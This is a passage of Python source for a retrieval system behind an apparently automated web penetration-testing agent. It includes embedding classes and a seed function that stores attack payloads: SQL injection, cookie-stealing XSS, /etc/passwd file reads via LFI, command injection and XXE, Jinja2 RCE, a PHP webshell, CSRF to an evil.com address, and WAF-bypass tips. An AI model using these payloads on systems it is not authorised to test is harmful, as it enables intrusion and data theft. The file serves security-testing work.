        if not isinstance(findings, list):
            findings = []
        technologies = data.get("technologies") or data.get("tech_stack") or []
        if isinstance(technologies, str):
            technologies = [technologies]
        if not isinstance(technologies, list):
            technologies = []

        lines = [
            f"Historical scan report for target: {target}",
            f"Scan date: {data.get('timestamp') or data.get('scan_date') or data.get('started_at') or 'unknown'}",
            "Technologies: " + ", ".join(str(item) for item in technologies[:80]),
            f"Findings: {len(findings)}",
        ]
        for finding in findings[:500]:
            if not isinstance(finding, dict):
                continue
            category = finding.get("category") or finding.get("type") or "unknown"
            severity = finding.get("severity") or "unknown"
            title = finding.get("title") or finding.get("name") or category
            url = finding.get("url") or finding.get("endpoint") or ""
            description = finding.get("description") or finding.get("evidence") or ""
            lines.append(
                f"- [{severity}] {category}: {title}; URL: {url}; "
                f"details: {str(description)[:1200]}"
            )
        text = self._redact_sensitive("\n".join(lines))
        imported = self.ingest_document(
            text,
            source=str(report_path.resolve()),
            title=report_path.name,
            collection="scan_results",
            metadata={"target": self._redact_sensitive(target)[:200], "kind": "scan_report",
                      "finding_count": len(findings)},
        )
        if imported:
            self._last_error = ""
        return imported

    @property
    def stats(self) -> dict:
        """Return RAG system statistics."""
        if not self._initialized:
            return {
                "status": "unavailable",
                "persist_dir": str(self.persist_dir),
                "embedding": self._embedding_name or "not selected",
                "error": self._init_error or self._last_error or "RAG has not been initialized",
            }
        stats = {
            "status": "active",
            "persist_dir": str(self.persist_dir),
            "embedding": self._embedding_name,
            "last_query_results": self._last_query_count,
            "last_error": self._last_error,
        }
        for name, col in self._collections.items():
            try:
                stats[f"{name}_count"] = col.count()
            except Exception as e:
                stats[f"{name}_count"] = "unavailable"
                stats[f"{name}_error"] = str(e)
        return stats

    def seed_knowledge_base(self):
        """Seed with common vulnerability knowledge (P7)."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return

        # Common web vulnerability techniques
        techniques = [
            {
                "category": "sqli",
                "technique": "Union-based SQL Injection",
                "payload": "' UNION SELECT NULL,NULL,version()--",
                "tool": "sqlmap_url",
            },
            {
                "category": "sqli",
                "technique": "Time-based Blind SQL Injection",
                "payload": "' AND SLEEP(5)--",
                "tool": "sqlmap_url",
            },
            {
                "category": "sqli",
                "technique": "Error-based SQL Injection",
                "payload": "' AND extractvalue(1,concat(0x7e,version()))--",
                "tool": "sqlmap_url",
            },
            {
                "category": "xss",
                "technique": "Reflected XSS basic",
                "payload": "<script>alert(document.cookie)</script>",
                "tool": "xss_test",
            },
            {
                "category": "xss",
                "technique": "XSS with event handler",
                "payload": "\" onmouseover=\"alert(1)\" x=\"",
                "tool": "xss_test",
            },
            {
                "category": "xss",
                "technique": "XSS SVG payload",
                "payload": "<svg/onload=alert(1)>",
                "tool": "xss_test",
            },
            {
                "category": "xss",
                "technique": "XSS img onerror",
                "payload": "<img src=x onerror=alert(1)>",
                "tool": "xss_test",
            },
            {
                "category": "lfi",
                "technique": "Linux LFI /etc/passwd",
                "payload": "../../../../etc/passwd",
                "tool": "lfi_test",
            },
            {
                "category": "lfi",
                "technique": "LFI null byte bypass",
                "payload": "../../../../etc/passwd%00",
                "tool": "lfi_test",
            },
            {
                "category": "lfi",
                "technique": "LFI double encoding",
                "payload": "..%252f..%252f..%252f..%252fetc/passwd",
                "tool": "lfi_test",
            },
            {
                "category": "ssrf",
                "technique": "SSRF to localhost",
                "payload": "http://127.0.0.1:80/admin",
                "tool": "curl_get",
            },
            {
                "category": "rce",
                "technique": "Command injection semicolon",
                "payload": "; id",
                "tool": "ssh_command",
            },
            {
                "category": "rce",
                "technique": "Command injection pipe",
                "payload": "| cat /etc/passwd",
                "tool": "ssh_command",
            },
            {
                "category": "xxe",
                "technique": "XXE basic file read",
                "payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                "tool": "curl_post",
            },
            {
                "category": "ssti",
                "technique": "SSTI Jinja2 detection",
                "payload": "{{7*7}}",
                "tool": "curl_get",
            },
            {
                "category": "ssti",
                "technique": "SSTI Jinja2 RCE",
                "payload": "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
                "tool": "curl_get",
            },
        ]

        for t in techniques:
            self.add_exploit_technique(**t)

        # ═══ NEW VULNERABILITY TECHNIQUES (v4) ═══
        v4_techniques = [
            # CSRF
            {"category": "csrf", "technique": "CSRF form auto-submit", "payload": '<form action="TARGET/change-email" method="POST"><input name="email" value="attacker@evil.com"><script>document.forms[0].submit()</script></form>', "tool": "csrf_test"},
            {"category": "csrf", "technique": "CSRF JSON body with fetch", "payload": 'fetch("TARGET/api/update",{method:"POST",credentials:"include",headers:{"Content-Type":"application/json"},body:\'{"email":"evil@x.com"}\'})', "tool": "csrf_test"},
            # CORS
            {"category": "cors", "technique": "CORS wildcard check", "payload": "curl -H 'Origin: https://evil.com' -I TARGET", "tool": "cors_test"},
            {"category": "cors", "technique": "CORS null origin bypass", "payload": "curl -H 'Origin: null' -I TARGET", "tool": "cors_test"},
            # JWT
            {"category": "jwt", "technique": "JWT none algorithm bypass", "payload": "Change alg to 'none', remove signature", "tool": "jwt_test"},
            {"category": "jwt", "technique": "JWT HMAC key confusion (RS256->HS256)", "payload": "Change RS256 to HS256, sign with public key", "tool": "jwt_test"},
            {"category": "jwt", "technique": "JWT weak secret brute-force", "payload": "hashcat -m 16500 jwt.txt -a 3 -w 2 rockyou.txt", "tool": "jwt_test"},
            # IDOR
            {"category": "idor", "technique": "IDOR sequential ID enumeration", "payload": "Loop over /api/users/1 through /api/users/100", "tool": "idor_test"},
            {"category": "idor", "technique": "IDOR via UUID prediction", "payload": "Check if UUIDs are v1 (time-based) and predictable", "tool": "idor_test"},
            # Open Redirect
            {"category": "open_redirect", "technique": "Open redirect URL bypass", "payload": "?url=//evil.com or ?url=https://target.com@evil.com", "tool": "open_redirect_test"},
            {"category": "open_redirect", "technique": "Open redirect with data URI", "payload": "?url=data:text/html,<script>alert(1)</script>", "tool": "open_redirect_test"},
            # CRLF
            {"category": "crlf", "technique": "CRLF header injection", "payload": "%0d%0aSet-Cookie:%20evil=value", "tool": "crlf_test"},
            {"category": "crlf", "technique": "CRLF response splitting", "payload": "%0d%0a%0d%0a<script>alert(1)</script>", "tool": "crlf_test"},
            # Host Header
            {"category": "host_header", "technique": "Host header injection for password reset poisoning", "payload": "Host: evil.com\r\nX-Forwarded-Host: evil.com", "tool": "host_header_test"},
            # HTTP Request Smuggling
            {"category": "smuggling", "technique": "CL.TE request smuggling", "payload": "Content-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG", "tool": "smuggling_test"},
            {"category": "smuggling", "technique": "TE.CL request smuggling", "payload": "Transfer-Encoding: chunked\r\nContent-Length: 3\r\n\r\n1\r\nZ\r\n0\r\n", "tool": "smuggling_test"},
            # GraphQL
            {"category": "graphql", "technique": "GraphQL introspection query", "payload": '{"query":"{__schema{types{name fields{name type{name}}}}}"}', "tool": "graphql_test"},
            {"category": "graphql", "technique": "GraphQL batch query abuse", "payload": '[{"query":"{viewer{name}}"},{"query":"{viewer{email}}"}]', "tool": "graphql_test"},
            # File Upload
            {"category": "file_upload", "technique": "File upload PHP webshell", "payload": "<?php system($_GET['cmd']); ?> as image.php.jpg", "tool": "file_upload_test"},
            {"category": "file_upload", "technique": "File upload SVG XSS", "payload": '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', "tool": "file_upload_test"},
            # Deserialization
            {"category": "deserialization", "technique": "Java deserialization ysoserial", "payload": "ysoserial CommonsCollections1 'id' | base64", "tool": "deserialization_test"},
            {"category": "deserialization", "technique": "PHP deserialization via unserialize", "payload": 'O:4:"User":1:{s:4:"role";s:5:"admin";}', "tool": "deserialization_test"},
            # WebSocket
            {"category": "websocket", "technique": "WebSocket CSWSH (Cross-Site WebSocket Hijacking)", "payload": "new WebSocket('wss://target.com/ws') from evil origin", "tool": "websocket_test"},
            # Race Condition
            {"category": "race_condition", "technique": "Race condition TOCTOU exploit", "payload": "Send 50 concurrent requests to /api/transfer", "tool": "race_condition_test"},
            # Cache Poisoning
            {"category": "cache_poison", "technique": "Web cache poisoning via X-Forwarded-Host", "payload": "X-Forwarded-Host: evil.com with cacheable response", "tool": "cache_poison_test"},
            # SSL/TLS
            {"category": "ssl", "technique": "SSL weak cipher detection", "payload": "nmap --script ssl-enum-ciphers -p 443 TARGET", "tool": "ssl_test"},
            {"category": "ssl", "technique": "SSL certificate validation", "payload": "openssl s_client -connect TARGET:443 -servername TARGET", "tool": "ssl_test"},
            # Cloud Misconfig
            {"category": "cloud_misconfig", "technique": "AWS S3 bucket enumeration", "payload": "aws s3 ls s3://TARGET-bucket --no-sign-request", "tool": "cloud_enum"},
            {"category": "cloud_misconfig", "technique": "Azure blob storage enumeration", "payload": "curl https://TARGET.blob.core.windows.net/TARGET?restype=container&comp=list", "tool": "cloud_enum"},
        ]

        for t in v4_techniques:
            self.add_exploit_technique(**t)

        # Common CVEs for popular software
        cves = [
            {"cve_id": "CVE-2021-44228", "description": "Log4Shell - Apache Log4j RCE via JNDI injection", "affected": "Apache Log4j 2.x < 2.15.0", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-44487", "description": "HTTP/2 Rapid Reset DDoS vulnerability", "affected": "HTTP/2 implementations", "severity": "high", "exploit_available": True},
            {"cve_id": "CVE-2024-3400", "description": "Palo Alto PAN-OS command injection in GlobalProtect", "affected": "PAN-OS 10.2, 11.0, 11.1", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-23397", "description": "Microsoft Outlook privilege elevation via NTLM relay", "affected": "Microsoft Outlook", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2021-26855", "description": "ProxyLogon - Microsoft Exchange SSRF to RCE", "affected": "Exchange Server 2013-2019", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-34362", "description": "MOVEit Transfer SQL injection to RCE", "affected": "MOVEit Transfer < 2023.0.1", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2022-22965", "description": "Spring4Shell - Spring Framework RCE via data binding", "affected": "Spring Framework 5.3.0-5.3.17", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2021-21972", "description": "VMware vCenter RCE via file upload", "affected": "vCenter Server 6.5-7.0", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-22515", "description": "Atlassian Confluence privilege escalation", "affected": "Confluence Data Center 8.0.0-8.5.1", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2024-21762", "description": "Fortinet FortiOS out-of-bound write RCE", "affected": "FortiOS 7.4.0-7.4.2", "severity": "critical", "exploit_available": True},
        ]

        for c in cves:
            self.add_cve_knowledge(**c)

        # Tool usage knowledge
        tool_tips = [
            {"tool_name": "sqlmap_url", "usage_pattern": "Test GET parameters for SQL injection", "tips": "Always include ?param=value in URL. Use --level=3 --risk=2 for thorough testing. Use --tamper for WAF bypass.", "common_errors": "URL without parameters, WAF blocking"},
            {"tool_name": "sqlmap_forms", "usage_pattern": "Auto-crawl and test all forms on a page", "tips": "Good for finding POST-based SQLi. Use --crawl=3 for deeper crawling.", "common_errors": "Timeout on large sites"},
            {"tool_name": "nuclei_scan", "usage_pattern": "Run template-based vulnerability scanning", "tips": "Use -severity critical,high for quick wins. Templates auto-update.", "common_errors": "Rate limiting, false positives on info severity"},
            {"tool_name": "gobuster_dir", "usage_pattern": "Directory bruteforce to find hidden paths", "tips": "Use -x php,html,txt,bak for common extensions. Try multiple wordlists.", "common_errors": "Blocked by WAF, slow on large wordlists"},
            {"tool_name": "xss_test", "usage_pattern": "Test parameter for reflected XSS", "tips": "Try multiple payloads: <script>, <img>, <svg>, event handlers. Check if output is HTML-encoded.", "common_errors": "Payload encoded/filtered by WAF"},
            # v4 new tool tips
            {"tool_name": "csrf_test", "usage_pattern": "Check forms for CSRF protection", "tips": "Look for missing CSRF tokens, SameSite cookie attribute. Test with POST requests.", "common_errors": "False positive when CSRF is in custom header"},
            {"tool_name": "cors_test", "usage_pattern": "Test CORS misconfiguration", "tips": "Try evil.com origin, null origin, subdomain reflection. Check Access-Control-Allow-Credentials.", "common_errors": "False positive when CORS only reflects non-credentialed"},
            {"tool_name": "jwt_test", "usage_pattern": "Test JWT vulnerabilities", "tips": "Check alg:none, HMAC/RSA confusion, weak secret. Decode with base64.", "common_errors": "Need valid JWT token first"},
            {"tool_name": "ssl_test", "usage_pattern": "Check SSL/TLS configuration", "tips": "Look for SSLv3, TLS 1.0/1.1, weak ciphers, expired certs.", "common_errors": "Port 443 may not be open"},
            {"tool_name": "graphql_test", "usage_pattern": "Test GraphQL endpoint security", "tips": "Try introspection query first. Check for excessive data exposure, nested query DoS.", "common_errors": "Endpoint not at /graphql"},
            {"tool_name": "multi_tool", "usage_pattern": "Run multiple tools in parallel", "tips": "Group independent recon tasks together. Max 5 tools at once. Good for initial recon phase.", "common_errors": "Don't mix dependent tools - results come back together"},
            {"tool_name": "set_auth", "usage_pattern": "Configure authentication for scanning", "tips": "Set cookies or Bearer token before testing authenticated endpoints.", "common_errors": "Cookie format should be key=value; key2=value2"},
            {"tool_name": "login_and_scan", "usage_pattern": "Auto-login and capture session", "tips": "Provide login URL, username, password. Cookies auto-captured for subsequent requests.", "common_errors": "Wrong form field names - check HTML first"},
        ]

        for t in tool_tips:
            self.add_tool_knowledge(**t)

        logger.info(f"[RAG] Knowledge base seeded: {len(techniques)} techniques, "
                    f"{len(cves)} CVEs, {len(tool_tips)} tool tips")


class OllamaEmbeddingFunction:
    """ChromaDB embedding function using Ollama's nomic-embed-text model.
    
    Has a circuit breaker: after the first connection failure, fails fast rather
    than retrying or returning invalid zero vectors.
    """

    def __init__(self, model: str = "nomic-embed-text", base_url: str = "http://localhost:11434"):
        self._model_name = model
        self.base_url = base_url.rstrip("/")
        self._ollama_down = False  # Circuit breaker flag
        self._failure_count = 0

    def name(self) -> str:
        """ChromaDB requires name() as a method."""
        return f"ollama_{self._model_name}"

    def __call__(self, input: list[str]) -> list[list[float]]:
        """Generate a batch of embeddings using Ollama's native batch API.
        
        Circuit breaker: if Ollama connection failed before, fail immediately
        without another network call or writing invalid vectors.
        """
        import httpx

        if self._ollama_down:
            raise RuntimeError("Ollama embedder is unavailable; refusing to emit invalid vectors.")
        if not input:
            return []

        texts = [str(text)[:8000] for text in input]
        for attempt in range(3):
            try:
                embeddings = self._embed_batch(httpx, texts)
                self._failure_count = 0
                return embeddings
            except httpx.HTTPStatusError as e:
                if e.response.status_code < 500 or attempt == 2:
                    self._ollama_down = e.response.status_code >= 500
                    logger.error("[RAG] Ollama embedding request failed: %s", e)
                    raise
                time.sleep(0.5 * (2 ** attempt))
            except (httpx.ConnectError, httpx.ConnectTimeout, httpx.ReadTimeout,
                    httpx.TimeoutException, ConnectionRefusedError, OSError) as e:
                self._ollama_down = True
                logger.warning("[RAG] Ollama embeddings unreachable/too slow (%s).", type(e).__name__)
                raise RuntimeError(
                    f"Ollama embedding request failed ({type(e).__name__}); "
                    "refusing to store invalid vectors."
                ) from e
            except Exception as e:
                logger.error("[RAG] Embedding error: %s", e)
                raise
        raise RuntimeError("Ollama embedding request failed after retries.")

    def _embed_batch(self, httpx, texts: list[str]) -> list[list[float]]:
        response = httpx.post(
            f"{self.base_url}/api/embed",
            json={"model": self._model_name, "input": texts},
            timeout=120.0,
        )
        if response.status_code in (404, 405):
            return self._embed_legacy(httpx, texts)
        if response.status_code in (400, 413, 500, 503) and len(texts) > 1:
            midpoint = len(texts) // 2
            return self._embed_batch(httpx, texts[:midpoint]) + self._embed_batch(httpx, texts[midpoint:])
        response.raise_for_status()
        embeddings = response.json().get("embeddings")
        RAGSystem._validate_embeddings(embeddings, expected_count=len(texts))
        return embeddings

    def _embed_legacy(self, httpx, texts: list[str]) -> list[list[float]]:
        """Use the older one-text API when the installed Ollama lacks /api/embed."""
        embeddings = []
        for text in texts:
            response = httpx.post(
                f"{self.base_url}/api/embeddings",
                json={"model": self._model_name, "prompt": text},
                timeout=120.0,
            )
            response.raise_for_status()
            embeddings.append(response.json().get("embedding", []))
        RAGSystem._validate_embeddings(embeddings, expected_count=len(texts))
        self._failure_count = 0
        return embeddings

    def embed_documents(self, input: list[str]) -> list[list[float]]:
        """ChromaDB calls this for batch document embedding."""
        return self.__call__(input)

    def embed_query(self, input: list[str]) -> list[list[float]]:
        """ChromaDB calls this for query embedding. Same as __call__."""
        return self.__call__(input)


class SentenceTransformerEmbeddingFunction:
    """Fallback embedding function using sentence-transformers (all-mpnet-base-v2).

    Used when Ollama is unavailable. Runs entirely locally (~420 MB model).
    Produces 768-dimensional embeddings natively — same as nomic-embed-text via
    Ollama, so ChromaDB collections stay dimension-consistent across providers.
    Avoids the cosine-similarity distortion that would occur when padding a
    384-dim model (all-MiniLM-L6-v2) with trailing zeros to 768 dims.
    """

    def __init__(self, model_name: str = "all-mpnet-base-v2"):
        self._model_name = model_name
        self._model = None
        self._available = None

    def is_available(self) -> bool:
        """Check if sentence-transformers is installed and model loads."""
        if self._available is not None:
            return self._available
        try:
            from sentence_transformers import SentenceTransformer
            self._model = SentenceTransformer(self._model_name)
            self._available = True
            return True
        except ImportError:
            logger.warning("[RAG] sentence-transformers not installed. pip install sentence-transformers")
            self._available = False
            return False
        except Exception as e:
            logger.warning(f"[RAG] sentence-transformers load error: {e}")
            self._available = False
            return False

    def name(self) -> str:
        return f"sentence_transformer_{self._model_name}"

    def __call__(self, input: list[str]) -> list[list[float]]:
        """Generate embeddings using sentence-transformers."""
        if not self._model:
            if not self.is_available():
                raise RuntimeError("sentence-transformers embedder is unavailable.")

        try:
            embeddings = self._model.encode(
                [text[:8000] for text in input],
                show_progress_bar=False,
                normalize_embeddings=True,
            )
            # all-mpnet-base-v2 natively produces 768-dim vectors —
            # no padding required, cosine similarity is not distorted.
            return [emb.tolist() for emb in embeddings]
        except Exception as e:
            logger.error(f"[RAG] sentence-transformers embedding error: {e}")
            raise RuntimeError(f"sentence-transformers embedding failed: {e}") from e

    def embed_documents(self, input: list[str]) -> list[list[float]]:
        return self.__call__(input)

    def embed_query(self, input: list[str]) -> list[list[float]]:
        return self.__call__(input)
